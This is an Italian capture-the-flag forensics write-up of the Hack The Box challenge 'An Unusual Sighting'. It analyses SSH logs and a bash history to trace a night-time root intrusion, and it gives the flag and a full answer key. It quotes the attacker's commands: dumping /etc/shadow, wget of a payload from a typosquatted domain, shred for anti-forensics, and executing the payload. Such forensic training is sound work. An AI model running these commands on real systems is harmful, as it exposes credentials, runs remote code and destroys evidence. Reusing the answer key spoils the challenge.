# An Unusual Sighting — HTB Forensics

**Categoria:** Forensics · **Difficoltà:** Very Easy
**Flag:** `HTB{4n_unusual_s1ght1ng_1n_SSH_l0gs!}`

---

## Scenario

> Mentre la squadra lavora al refactoring di una nuova applicazione CMS per la competizione,
> ci si accorge che parte del lavoro svolto sta misteriosamente sparendo. Vengono estratti
> i **log SSH** e la **bash history** dal dev server per scoprire il responsabile.
>
> **Nota:** orario operativo di Korp: **09:00 – 19:00**.
> **Nota 2:** tutti i timestamp sono nel formato in cui appaiono nei log.

Il servizio della challenge pone una serie di domande; rispondendo correttamente a tutte si ottiene la flag.

## File forniti

```
forensics_an_unusual_sighting.zip
└── forensics_an_unusual_sighting/
    ├── bash_history.txt   (85 righe) — comandi eseguiti sul dev server
    └── sshd.log          (147 righe) — log del server SSH (porta 2221)
```

---

## Analisi

### 1. Il server SSH

Dalla riga 1 di `sshd.log` e dai campi `... on <IP> port <PORT>` di ogni connessione:

```
[2024-01-19 12:59:11] Server listening on 0.0.0.0 port 2221.
... Connection from <attacker> ... on 100.107.36.130 port 2221 ...
```

→ **SSH server: `100.107.36.130:2221`** (porta non standard).

### 2. Pattern di login legittimi

Ogni sessione segue lo schema:

```
Connection from <IP> port <X>        ← handshake
Failed publickey for <user> ...      ← la chiave pubblica non è autorizzata
Accepted password for <user> ...     ← login con password
Starting session: shell ...          ← shell aperta
```

Il **primo login riuscito** è il primo `Accepted password`:

```
[2024-02-13 11:29:50] Accepted password for root from 100.81.51.199 port 63172 ssh2
```

→ **Primo login riuscito: `2024-02-13 11:29:50`**

Gli accessi legittimi arrivano da range **`100.x` / `101.x` / `102.x`** (rete interna/VPN Tailscale-CGNAT) e sempre in **orario operativo 09:00–19:00**.

### 3. Il login anomalo

Una sola sessione rompe entrambi i pattern (IP e orario):

```
[2024-02-19 04:00:14] Connection from 2.67.182.119 port 60071 on 100.107.36.130 port 2221
[2024-02-19 04:00:14] Failed publickey for root from 2.67.182.119 port 60071 ssh2: ECDSA SHA256:OPkBSs6okUKraq8pYo4XwwBg55QSo210F09FCe1-yj4
[2024-02-19 04:00:14] Accepted password for root from 2.67.182.119 port 60071 ssh2
[2024-02-19 04:00:14] Starting session: shell on pts/2 for root from 2.67.182.119 port 60071 id 0
...
[2024-02-19 04:38:17] Disconnected from user root 2.67.182.119 port 60071
```

Indicatori di compromissione:

| Elemento | Valore | Perché è anomalo |
|---|---|---|
| IP attaccante | `2.67.182.119` | Unico IP pubblico "esterno"; tutti gli altri sono della rete interna |
| Utente | `root` | Accesso diretto come root |
| Orario | `04:00:14`, 19 feb | Notte fonda, **fuori** dall'orario operativo 09:00–19:00 |
| Login immediato | connect + `Accepted password` nello stesso secondo, **zero** tentativi falliti | password di root già nota → credenziali trafugate, non brute-force |
| Fingerprint chiave | `SHA256:OPkBSs6okUKraq8pYo4XwwBg55QSo210F09FCe1-yj4` (ECDSA) | impronta della chiave pubblica presentata dall'attaccante (IoC) |

→ **Login anomalo: `2024-02-19 04:00:14`** · **Fingerprint: `OPkBSs6okUKraq8pYo4XwwBg55QSo210F09FCe1-yj4`**

### 4. Cosa ha fatto l'attaccante (`bash_history.txt`)

Il blocco delle 04:00 del 19 febbraio combacia col login SSH (4 secondi dopo):

```
[2024-02-19 04:00:18] whoami                                                   ← recon
[2024-02-19 04:00:20] uname -a
[2024-02-19 04:00:40] cat /etc/passwd
[2024-02-19 04:01:01] cat /etc/shadow                                          ← dump hash password
[2024-02-19 04:01:15] ps faux
[2024-02-19 04:02:27] wget https://gnu-packages.com/.../latest.tar.gz -O /tmp/latest_iproute.tar.gz   ← payload da dominio fasullo
[2024-02-19 04:10:02] tar xvf latest.tar.gz
[2024-02-19 04:12:02] shred -zu latest.tar.gz                                  ← anti-forensics
[2024-02-19 04:14:02] ./setup                                                  ← esecuzione malware
```

- **Primo comando:** `whoami`
- **Ultimo comando prima del logout:** `./setup`
- Dominio malevolo di typosquatting: `gnu-packages.com` (finto GNU), payload mascherato da `iproute2`.
- `shred -zu` usato per distruggere le prove (spiega il "lavoro che spariva").

---

## Timeline dell'attacco

```
04:00:14  SSH: root entra da 2.67.182.119 (password accettata subito)
04:00:18  whoami, uname -a, cat /etc/passwd, cat /etc/shadow, ps faux   (ricognizione)
04:02:27  wget payload da gnu-packages.com → /tmp                        (download malware)
04:10:02  tar xvf + shred -zu                                           (estrazione + anti-forensics)
04:14:02  ./setup                                                        (esecuzione)
04:38:17  SSH: disconnesso
```

---

## Risposte alle domande della challenge

| # | Domanda | Risposta |
|---|---------|----------|
| 1 | IP:PORT del server SSH | `100.107.36.130:2221` |
| 2 | Orario del primo login riuscito | `2024-02-13 11:29:50` |
| 3 | Orario del login anomalo | `2024-02-19 04:00:14` |
| 4 | Fingerprint della chiave pubblica dell'attaccante | `OPkBSs6okUKraq8pYo4XwwBg55QSo210F09FCe1-yj4` |
| 5 | Primo comando eseguito dopo il login | `whoami` |
| 6 | Ultimo comando prima del logout | `./setup` |

> Nota: le risposte orarie vanno date nel **formato dei log** (`YYYY-MM-DD HH:MM:SS`), non solo `HH:MM:SS`.

## Flag

```
HTB{4n_unusual_s1ght1ng_1n_SSH_l0gs!}
```

---

## Lezioni / IoC

- **Login root fuori orario** da IP esterno = red flag immediata; incrociare sempre orario operativo + provenienza.
- **Connect + Accepted nello stesso secondo senza fallimenti** = credenziali già note (furto/riuso), non brute-force.
- Il **fingerprint della chiave** nelle righe `Failed publickey` è un IoC riusabile per correlare lo stesso attore su altri host.
- Attenzione al **typosquatting di domini** di pacchetti (`gnu-packages.com`) e all'uso di `shred` come tecnica anti-forensics.
